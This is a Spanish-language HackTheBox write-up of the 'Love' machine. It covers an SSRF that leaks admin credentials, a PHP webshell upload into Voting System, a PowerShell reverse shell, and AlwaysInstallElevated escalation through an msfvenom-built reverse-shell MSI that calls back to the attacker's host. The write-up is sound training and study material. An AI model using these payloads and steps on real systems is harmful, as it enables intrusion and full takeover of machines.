+++ 
draft = false
date = 2025-11-24T19:39:22Z
title = "Love Machine - HackTheBox"
kind = "machine"
os = "Windows"
difficulty = "Easy"
description = "Writeup de Love (HTB, Easy): explotación de Voting System para obtener una shell y escalada en Windows con AlwaysInstallElevated instalando un MSI malicioso."
slug = ""
authors = []
tags = []
categories = []
externalLink = ""
series = []
+++

# Enumeración
Partimos realizando un escaneo de los puertos abiertos de la máquina víctima de la siguiente forma.
**Comando:**
```bash
nmap -p- --open -sS -vvv --min-rate 5000 -n -Pn 10.10.10.239 -oG allPorts
```
<img alt="Captura de Love Machine: Enumeración" width="471" height="366" decoding="async" src="/images/Pasted image 20251108011547.png">

Vemos que en el puerto 443 que corresponde al servicio HTTPS, nos muestra información sobre un subdominio llamado `staging.love.htb`

<img alt="Captura de Love Machine: Enumeración" width="1164" height="191" loading="lazy" decoding="async" src="/images/Pasted image 20251108011952.png">

Por tanto procederemos a agregar el dominio y subdominio a nuestro `/etc/hosts`

<img alt="Captura de Love Machine: Enumeración" width="701" height="218" loading="lazy" decoding="async" src="/images/Pasted image 20251108181655.png">

# Enumeración HTTP

Primeramente corremos el script de nmap `http-enum` para realizar un fuzzeo rápido

```bash
nmap -p80 --script http-enum 10.10.10.239
```
Encontrando los siguientes directorios:

<img alt="Captura de Love Machine: Enumeración HTTP" width="1491" height="246" loading="lazy" decoding="async" src="/images/Pasted image 20251108181835.png">

Además vemos el puerto 5000 que corre el servicio `http` y el puerto 80.
Enumerando el puerto 5000 vemos que solo tenemos una página que nos muestra el código 403, es decir que no estamos autorizados a ver el contenido

<img alt="Captura de Love Machine: Enumeración HTTP" width="1004" height="335" loading="lazy" decoding="async" src="/images/Pasted image 20251108012305.png">

En el puerto 80 probaremos el dominio `love.htb`, el cual contiene un login que nos pide ID

<img alt="Captura de Love Machine: Enumeración HTTP" width="693" height="431" loading="lazy" decoding="async" src="/images/Pasted image 20251108181949.png">

y en la ruta  `love.htb/admin/index.php` encontramos otro login de administrador, que nos pide usuarios

<img alt="Captura de Love Machine: Enumeración HTTP" width="626" height="458" loading="lazy" decoding="async" src="/images/Pasted image 20251108182020.png">

Ahora analizando el subdominio `staging.love.htb` tenemos una herramienta que nos permite escanear archivos

<img alt="Captura de Love Machine: Enumeración HTTP" width="1250" height="854" loading="lazy" decoding="async" src="/images/Pasted image 20251108182148.png">

En la ruta `http://staging.love.htb/beta.php` nos da la opción de poner algún url

<img alt="Captura de Love Machine: Enumeración HTTP" width="1036" height="396" loading="lazy" decoding="async" src="/images/Pasted image 20251108182216.png">

Como nos permite usar url probaremos realizar un SSRF, poniendo `http://localhost` vemos que carga la página del puerto 80 `love.htb`

<img alt="Captura de Love Machine: Enumeración HTTP" width="1067" height="407" loading="lazy" decoding="async" src="/images/Pasted image 20251108182320.png">

Como vimos en el escaneo inicial que el puerto 5000 está corriendo el servicio `HTTP` probamos ver si hay alguna información relevante, y obtenemos las credenciales de administrador `admin:@LoveIsInTheAir!!!!`

<img alt="Captura de Love Machine: Enumeración HTTP" width="991" height="645" loading="lazy" decoding="async" src="/images/Pasted image 20251108182545.png">

Utilizamos las credenciales en `http://love.htb/admin/index.php` y entramos al dashboard de admin

<img alt="Captura de Love Machine: Enumeración HTTP" width="1903" height="873" loading="lazy" decoding="async" src="/images/Pasted image 20251108182700.png">

# Explotación de VotingSystem

Buscando por vulnerabilidades de `VotingSystem` en la web, nos encontramos con lo siguiente

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="1076" height="294" loading="lazy" decoding="async" src="/images/Pasted image 20251108182814.png">

Viendo el payload tenemos lo siguiente

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="1055" height="450" loading="lazy" decoding="async" src="/images/Pasted image 20251108182836.png">

Se ve una petición POST hacia `/admin/candidates_add.php`, y que el código malicioso se inserta en un archivo subido llamado "photo"

En el dashboard existe el botón de `candidates`

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="275" height="521" loading="lazy" decoding="async" src="/images/Pasted image 20251108183019.png">

Al agregar un candidato nos pide crear una `Position`

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="782" height="667" loading="lazy" decoding="async" src="/images/Pasted image 20251108183041.png">

Y el campo de position también está en el dashboard, lo creamos

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="790" height="320" loading="lazy" decoding="async" src="/images/Pasted image 20251108183107.png">

Y ahora llenamos los campos, subiendo una imagen cualquiera

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="797" height="667" loading="lazy" decoding="async" src="/images/Pasted image 20251108183151.png">

Interceptamos la petición con `burpsuite` y agregamos la siguiente webshell

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="808" height="137" loading="lazy" decoding="async" src="/images/Pasted image 20251108183347.png">

Quedando la petición de la siguiente forma, cambiando la extensión del `filename=` a `.php`

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="610" height="624" loading="lazy" decoding="async" src="/images/Pasted image 20251108183419.png">

Vemos que en la web se ve la foto con un error

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="1563" height="339" loading="lazy" decoding="async" src="/images/Pasted image 20251108183505.png">

Inspeccionando la foto encontramos la ruta `images/gato.php`

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="745" height="360" loading="lazy" decoding="async" src="/images/Pasted image 20251108183549.png">

Ahora usamos el parametro cmd para usar algun comando de la siguiente forma `http://love.htb/images/gato.php?cmd=whoami`

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="667" height="117" loading="lazy" decoding="async" src="/images/Pasted image 20251108183628.png">

En `https://www.revshells.com/` buscamos una reverse shell en powershell encoded en base64

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="1160" height="881" loading="lazy" decoding="async" src="/images/Pasted image 20251108183733.png">

Nos ponemos en escucha

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="569" height="132" loading="lazy" decoding="async" src="/images/Pasted image 20251108183811.png">

y mandamos el codigo de powershell

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="1658" height="181" loading="lazy" decoding="async" src="/images/Pasted image 20251108183833.png">

Obteniendo la shell

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="829" height="277" loading="lazy" decoding="async" src="/images/Pasted image 20251108183853.png">

Obtenemos la flag de usuario

<img alt="Captura de Love Machine: Explotación de VotingSystem" width="789" height="388" loading="lazy" decoding="async" src="/images/Pasted image 20251108190313.png">

# Escalada de privilegios

Utilizaremos la herramienta `Winpeas` para buscar formas de escalar privilegios en windows, del siguiente link de github `https://github.com/peass-ng/PEASS-ng/releases/tag/20251101-a416400b`

Descargamos la versión `WinPEASx64.exe`

<img alt="Captura de Love Machine: Escalada de privilegios" width="1431" height="616" loading="lazy" decoding="async" src="/images/Pasted image 20251108190614.png">

Para descargarlo usaremos wget

<img alt="Captura de Love Machine: Escalada de privilegios" width="1063" height="675" loading="lazy" decoding="async" src="/images/Pasted image 20251108190703.png">

Corremos el script con el siguiente comando, el script si no muestra nada mientras carga debemos esperar

```powershell
./winPEASx64.exe
```

Encontramos una forma de escalar privilegios

<img alt="Captura de Love Machine: Escalada de privilegios" width="1617" height="140" loading="lazy" decoding="async" src="/images/Pasted image 20251108192234.png">

Tenemos los parámetros 

```powershell
AlwaysInstallElevated set to 1 in HKLM!
AlwaysInstallElevated set to 1 in HKCU!
```

Si vemos el link que nos recomiendan en hacktricks `https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html#alwaysinstallelevated`
Nos dice que podemos ejecutar archivos `.msi` como administrator

<img alt="Captura de Love Machine: Escalada de privilegios" width="789" height="205" loading="lazy" decoding="async" src="/images/Pasted image 20251108192356.png">

y nos dan un script que permite agregar un usuario

<img alt="Captura de Love Machine: Escalada de privilegios" width="814" height="160" loading="lazy" decoding="async" src="/images/Pasted image 20251108192442.png">

Pero nosotros crearemos una reverse shell con `msfvenom` y se ejecutará como `administrator`, dandonos la shell con ese privilegio. Utilizaremos el siguiente comando

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.10 LPORT=4444 -f msi -o reverse.msi
```

<img alt="Captura de Love Machine: Escalada de privilegios" width="1266" height="218" loading="lazy" decoding="async" src="/images/Pasted image 20251108192826.png">

Compartimos el archivo con un servidor web, y nos ponemos en escucha en el puerto 4444

<img alt="Captura de Love Machine: Escalada de privilegios" width="778" height="231" loading="lazy" decoding="async" src="/images/Pasted image 20251108192907.png">

y en la máquina víctima descargamos el archivo con wget

<img alt="Captura de Love Machine: Escalada de privilegios" width="1069" height="277" loading="lazy" decoding="async" src="/images/Pasted image 20251108193002.png">

Para correr nuestro `reverse.msi` utilizaremos el siguiente comando

```powershell
msiexec /quiet /i reverse.msi
```

Y obtenemos la consola como administrator

<img alt="Captura de Love Machine: Escalada de privilegios" width="895" height="425" loading="lazy" decoding="async" src="/images/Pasted image 20251108193111.png">

Y obtenemos la flag de root.txt

<img alt="Captura de Love Machine: Escalada de privilegios" width="633" height="326" loading="lazy" decoding="async" src="/images/Pasted image 20251108193141.png">
